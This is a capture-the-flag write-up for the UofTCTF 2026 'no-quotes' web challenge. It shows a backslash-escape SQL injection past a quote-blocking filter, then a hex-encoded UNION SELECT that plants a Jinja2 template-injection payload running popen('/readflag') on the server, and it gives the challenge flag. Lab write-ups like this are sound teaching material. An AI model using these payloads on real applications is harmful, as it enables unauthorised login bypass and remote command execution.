# [Baby web] - Write-up

---
**Catégorie :** Web
**Link :** https://github.com/UofTCTF/uoftctf-2026-chals-public/tree/main/no-quotes

---

<br>

## Introduction
<pre style="white-space: pre-wrap;"><code>
Unless it's from "Go Go Squid!", no quotes are allowed here! Let this wholesome quote heal your soul:

Ai Qing: "If you didn't know about robot combat back then, what would you be doing?"

Wu Bai: "There's no if. As long as you're here, I'll be here."
</code></pre>

<br>

## Overview

The goal of this web challenge was to exploit an SQL injection to bypass authentication and inject malicious code (SSTI) in order to execute commands on the server and read the flag.

<br>

## Recon

By examining the source code (```app.py```), we identified the following points:
- **WAF**
```
def waf(value: str) -> bool:
blacklist = ["'", '"']
return any(char in value for char in blacklist)
```

The filter here is very simple; it only blocks quotation marks ( `"` and `'` ). But we can use backslashes (`\`).

If we set username to `\`, the query becomes: ```WHERE username = ('\') AND password = ('{password}')```

The backslash escapes the closing quote of the username field. This causes the SQL engine to treat the rest of the query (up until the opening quote of the password field) as part of the username string.

- **SQL injection vulnerability**
```Python
query = (
    "SELECT id, username FROM users "
    f"WHERE username = ('{username}') AND password = ('{password}')"
)
```

The input data is directly integrated into the query.
The % operator performs string formatting using the username stored in the session. If we can control the username stored in the database (or returned by our SQLi), we can execute Jinja2 template code.

- **SSTI vulnerability**
```Python
@app.get ("/home")
def home():
…
return render_template_string(open("templates/home.html").read() % session["user"])
```

After logging in, the username registered in the session is displayed via `render_template_string`, which means that any Jinja2 code contained in that username will be executed.

<br>

## Exploitation

We need to craft a password that completes the broken SQL logic from the backslash in the username. So the password begin with `)`

Since we want to control the username returned by the query to trigger SSTI, we should use a `UNION SELECT`.

Since we cannot use quotation marks (due to the WAF), we use hexadecimal encoding to write text in SQL.

The query requests two columns (id, username), so we inject:
```UNION SELECT 1, {HEX_SSTI_PAYLOAD}; #```

Here is the payload we must to use : 

**Username:** ```\```
**Password:** ```) UNION SELECT 1, {HEX_SSTI_PAYLOAD}; #```

<br>

Let's try with ```{{7*7}}```

The payload become:
**Username:** ```\```
**Password:** ```) UNION SELECT 1, 0x7b7b372a377d7d; #```

![ssti_poc](./images/ssti_poc.png)

The page returns 49, so the payload is working.

<br>

To read the flag we use this SSTI payload :
```
{{ ''.__class__.__mro__[1].__subclasses__()[156].__init__.__globals__['popen']('/readflag 2>&1').read() }}
```

So the payload become:

**Username:** ```\```
**Password:** ```) UNION SELECT 1, 0x7b7b2027272e5f5f636c6173735f5f2e5f5f6d726f5f5f5b315d2e5f5f737562636c61737365735f5f28295b3135365d2e5f5f696e69745f5f2e5f5f676c6f62616c735f5f5b27706f70656e275d28272f72656164666c616720323e263127292e726561642829207d7d; #```

:tada:

![flag](./images/flag.png)

:triangular_flag_on_post:
Flag: uoftctf{w0w_y0u_5UcC355FU1Ly_Esc4p3d_7h3_57R1nG!}:triangular_flag_on_post: